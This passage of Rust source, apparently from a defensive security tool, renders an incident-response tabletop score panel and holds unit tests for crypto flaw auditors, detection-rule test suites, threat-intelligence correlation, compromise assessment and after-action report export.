                .block(
                    "blue-crypto-tt-missed",
                    missed
                        .iter()
                        .enumerate()
                        .map(|(idx, c)| {
                            grid::Line::new(
                                format!("blue-crypto-tt-missed-{idx}"),
                                vec![grid::words(&ink, c.as_str(), ink.body)],
                            )
                        })
                        .collect(),
                ),
            )
        };
        if !session.evaluations().is_empty() {
            let lines = session
                .evaluations()
                .iter()
                .enumerate()
                .map(|(idx, ev)| {
                    let tone = if u64::from(ev.earned_points) * 4 >= u64::from(ev.max_points) * 3 {
                        Tone::Success
                    } else {
                        Tone::Warning
                    };
                    grid::Line::new(
                        format!("blue-crypto-tt-eval-{idx}"),
                        vec![
                            grid::words(&ink, ev.phase.to_string(), ink.body),
                            grid::words(
                                &ink,
                                format!("{}. {}", ev.selected_choice_label, ev.feedback),
                                ink.body,
                            ),
                            grid::data(
                                &grid::Ink::of(cx.theme()),
                                format!("{} of {}", ev.earned_points, ev.max_points),
                                tone_ink(cx.theme(), tone),
                            )
                            .text_align(TextAlign::End),
                            grid::figure(&ink, format!("+{}", ev.rubric_points)),
                        ],
                    )
                })
                .collect();
            scroll = scroll
                .child(ui::section_header(
                    cx,
                    "blue-crypto-tt-evals-head",
                    "Decisions",
                    std::iter::empty::<El<App>>(),
                ))
                .child(
                    grid::Table::new(
                        &grid::Ink::of(cx.theme()),
                        &[
                            grid::Col::text("Phase", 120.0).drops(2),
                            grid::Col::fill("Decision", 160.0),
                            grid::Col::num("Points", 80.0),
                            grid::Col::num("Rubric", 64.0).drops(1),
                        ],
                    )
                    .fit(width)
                    .block("blue-crypto-tt-evals", lines),
                );
        }
    } else {
        scroll = scroll.child(note(
            cx,
            "blue-crypto-tt-score-idle",
            "The score appears once a scenario is running.",
            None,
        ));
    }

    if let Some(aar) = &st.tabletop_aar {
        let md = aar.export_markdown();
        let copy = md.clone();
        scroll = scroll
            .child(ui::section_header(
                cx,
                "blue-crypto-tt-aar-head",
                "After-action report",
                [
                    ui::tag(
                        cx,
                        format!("{} of 100, grade {}", aar.score, aar.grade),
                        Tone::Neutral,
                    ),
                    ui::icon_button(
                        cx,
                        "blue-crypto-tt-copy-aar",
                        "Copy report as Markdown",
                        Builtin::Copy,
                    )
                    .on_press(move |s: &mut App, act: &mut Act| {
                        act.copy(copy.clone());
                        s.toast(Tone::Success, "Copied the after-action report.");
                    })
                    .build(cx),
                ],
            ))
            .child(preview(cx, "blue-crypto-tt-aar", &md));
    }

    col()
        .key("blue-crypto-tt-right")
        .w_full()
        .h_full()
        .child(ui::section_header(
            cx,
            "blue-crypto-tt-right-head",
            "Score",
            std::iter::empty::<El<App>>(),
        ))
        .child(scroll)
}

// ---- Unit Tests ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use penta_proxy::WELCH_SIGNIFICANCE_THRESHOLD;

    #[test]
    fn crypto_auditors_detect_real_flaws_and_all_nist_rfc_kats_pass()
    -> Result<(), Box<dyn std::error::Error>> {
        // 1. OAuth2/OIDC vulnerable vs hardened
        let vuln_oauth: OAuthFlowSample = serde_json::from_str(&sample_oauth_flow_json(false))?;
        let vuln_findings = audit_oauth_oidc_flow(&vuln_oauth);
        assert!(vuln_findings.len() >= 5);
        assert!(vuln_findings.iter().any(|f| f.id == "oauth-implicit-flow"));
        assert!(vuln_findings.iter().any(|f| f.id == "oauth-pkce-plain"));
        assert!(vuln_findings.iter().any(|f| f.id == "oauth-reused-state"));

        let safe_oauth: OAuthFlowSample = serde_json::from_str(&sample_oauth_flow_json(true))?;
        assert!(audit_oauth_oidc_flow(&safe_oauth).is_empty());

        // 2. SAML 2.0 XSW & SHA-1 vs hardened
        let saml_findings = audit_saml_assertion(&sample_saml_xml(false))?;
        assert!(
            saml_findings
                .iter()
                .any(|f| f.id == "saml-xsw-multiple-assertions")
        );
        assert!(
            saml_findings
                .iter()
                .any(|f| f.id == "saml-weak-sha1-digest")
        );
        assert!(audit_saml_assertion(&sample_saml_xml(true))?.is_empty());

        // 3. Nonce/IV reuse & Welch's t-test timing side-channel
        let nonces: Vec<NonceSample> = serde_json::from_str(&sample_nonce_samples_json())?;
        let nonce_findings = detect_nonce_iv_reuse(&nonces);
        assert!(
            nonce_findings
                .iter()
                .any(|f| f.cwe == "CWE-323" && f.severity == CryptoAuditSeverity::Critical)
        );
        assert!(nonce_findings.iter().any(|f| f.cwe == "CWE-329"));

        let (b_str, c_str) = sample_timing_series(true);
        let leaky_report =
            analyze_timing_side_channel(&parse_timing_csv(&b_str)?, &parse_timing_csv(&c_str)?);
        assert!(leaky_report.significant_leak);
        assert!(leaky_report.welch_t.abs() >= WELCH_SIGNIFICANCE_THRESHOLD);
        assert!(leaky_report.finding.is_some());

        let (b_ct, c_ct) = sample_timing_series(false);
        let ct_report =
            analyze_timing_side_channel(&parse_timing_csv(&b_ct)?, &parse_timing_csv(&c_ct)?);
        assert!(!ct_report.significant_leak);
        assert!(ct_report.finding.is_none());

        // 4. Key zeroization checker
        assert!(!audit_key_zeroization_source(&sample_zeroization_source(false)).is_empty());
        assert!(audit_key_zeroization_source(&sample_zeroization_source(true)).is_empty());

        // 5. NIST/RFC KAT suite
        let kat = run_crypto_test_vectors();
        assert!(kat.all_passed);
        assert!(kat.total >= 6);
        assert_eq!(kat.passed, kat.total);
        Ok(())
    }

    #[test]
    fn detection_runner_evaluates_yara_sigma_falco_and_exports_packs()
    -> Result<(), Box<dyn std::error::Error>> {
        for kind in [
            DetectionRuleKind::Yara,
            DetectionRuleKind::Sigma,
            DetectionRuleKind::Falco,
        ] {
            let (rule_src, fixtures_json) = sample_detection_bundle(kind);
            let rule = DetectionRuleInput {
                kind,
                source: rule_src,
            };
            let cases: Vec<DetectionTestCase> = serde_json::from_str(&fixtures_json)?;
            let report = run_detection_test_suite(&rule, &cases)?;
            assert!(report.passed, "built-in {kind:?} rule suite must pass");
            assert_eq!(report.tp, 1);
            assert_eq!(report.fp, 0);
            assert_eq!(report.tn, 2);
            assert_eq!(report.fn_count, 0);
            assert!((report.precision - 1.0).abs() < 1e-9);
            assert!((report.recall - 1.0).abs() < 1e-9);

            let pack = export_detection_rule_pack(&rule)?;
            assert!(pack.sigma_yaml.contains("title:"));
            assert!(!pack.kql_query.trim().is_empty());
            assert!(!pack.spl_query.trim().is_empty());
        }
        Ok(())
    }

    #[test]
    fn cti_correlation_compromise_assessment_and_purple_mttd_work_end_to_end()
    -> Result<(), Box<dyn std::error::Error>> {
        // KEV + STIX + Asset/Finding correlation
        let kev = parse_kev_catalog(&sample_kev_json())?;
        assert_eq!(kev.len(), 2);
        let stix = parse_stix_bundle(&sample_stix_json())?;
        assert!(stix.iocs.len() >= 3);

        let mut graph = AssetGraph::new();
        let mut findings = Vec::new();
        augment_with_sample_cti_target(&mut graph, &mut findings);
        let corr = correlate_cti_with_assets(&graph, &findings, &kev, &stix);
        assert!(corr.kev_hit_count >= 1);
        assert!(corr.ransomware_kev_hit_count >= 1);
        assert!(corr.stix_ioc_hit_count >= 1);
        assert_eq!(corr.matched_findings.len(), 1);
        assert!(corr.matched_findings[0].in_kev);
        assert!(corr.matched_findings[0].priority_boost > 0);

        // Compromise assessment across Okta, Entra ID, GitHub
        for source in [
            AuditLogSource::Okta,
            AuditLogSource::EntraId,
            AuditLogSource::GitHub,
        ] {
            let timeline = ingest_audit_timeline(source, &sample_audit_log(source))?;
            assert!(!timeline.events.is_empty());
            let assessment = run_compromise_assessment(&timeline);
            assert!(
                !assessment.findings.is_empty(),
                "{source} sample must surface compromise findings"
            );
            assert!(assessment.risk_score > 0);
            assert!(!assessment.attack_techniques_observed.is_empty());
        }

        // Purple ATT&CK MTTD summary
        let sims: Vec<PurpleSimulationEvent> =
            serde_json::from_str(&sample_purple_simulations_json())?;
        let mttd = compute_purple_mttd(&sims);
        assert_eq!(mttd.total_simulations, 5);
        assert_eq!(mttd.detected_simulations, 4);
        assert_eq!(mttd.missed_simulations, 1);
        assert_eq!(mttd.blind_spots, vec!["T1528".to_string()]);
        assert!(mttd.median_mttd_secs.is_some());
        assert!(mttd.p95_mttd_secs.is_some());
        Ok(())
    }

    #[test]
    fn ir_tabletop_simulator_progresses_scores_and_exports_markdown_aar()
    -> Result<(), Box<dyn std::error::Error>> {
        let scenarios = builtin_tabletop_scenarios();
        assert!(scenarios.len() >= 4);

        let first = scenarios.first().ok_or("at least one scenario")?;
        let mut session = TabletopSession::start(&first.id)?;
        assert!(!session.is_complete());

        while let Some(inject) = session.current_inject() {
            let best_choice = inject
                .choices
                .first()
                .ok_or("inject must have choices")?
                .id
                .clone();
            let keywords: String = inject
                .rubric_criteria
                .iter()
                .filter_map(|c| c.keywords.first())
                .cloned()
                .collect::<Vec<_>>()
                .join(" ");
            let eval = session.advance(&best_choice, &keywords)?;
            assert!(eval.earned_points > 0);
        }

        assert!(session.is_complete());
        let live_phases = live_phase_breakdown(&session);
        assert_eq!(live_phases.len(), IrPhase::ALL.len());

        let aar = session.finalize()?;
        assert!(aar.score >= 85);
        let md = aar.export_markdown();
        assert!(md.contains("NIST SP 800-61r3"));
        assert!(md.contains(&first.title));
        assert!(md.contains("## Missed Controls"));
        Ok(())
    }

    #[test]
    fn parsers_utf8_truncation_and_state_defaults_are_safe()
    -> Result<(), Box<dyn std::error::Error>> {
        assert!(parse_timing_csv("").is_err());
        assert!(parse_timing_csv("100, bad_val, 200").is_err());
        assert_eq!(parse_timing_csv("100, 200; 300")?, vec![100, 200, 300]);

        let multibyte = "αβγδεζηθικλμ";
        assert_eq!(truncate_chars(multibyte, 5), "αβγδε…");
        assert_eq!(truncate_chars("ok", 8), "ok");

        let st = State::default();
        assert!(!st.crypto_findings.is_empty());
        assert!(st.timing_report.is_some());
        assert!(st.kat_report.as_ref().is_some_and(|k| k.all_passed));
        assert!(st.det_report.as_ref().is_some_and(|r| r.passed));
        assert!(st.det_pack.is_some());
        assert!(st.audit_report.is_some());
        assert!(st.purple_report.is_some());
        assert!(st.tabletop_session.is_some());
        Ok(())
    }

    #[test]
    fn timing_verdict_calls_an_undefined_t_inconclusive_not_constant_time()
    -> Result<(), Box<dyn std::error::Error>> {
        let one_each = TimingVerdict::of(&analyze_timing_side_channel(&[100], &[900]));
        assert_eq!(one_each.tag, "Insufficient samples");
        assert_eq!(one_each.tone, Tone::Warning);

        let flat = TimingVerdict::of(&analyze_timing_side_channel(&[100, 100], &[100, 100]));
        assert_eq!(flat.tag, "Zero variance");
        assert_eq!(flat.tone, Tone::Warning);

        let (b, c) = sample_timing_series(false);
        let ct = analyze_timing_side_channel(&parse_timing_csv(&b)?, &parse_timing_csv(&c)?);
        assert_eq!(TimingVerdict::of(&ct).tag, "Constant-time OK");
        Ok(())
    }
}
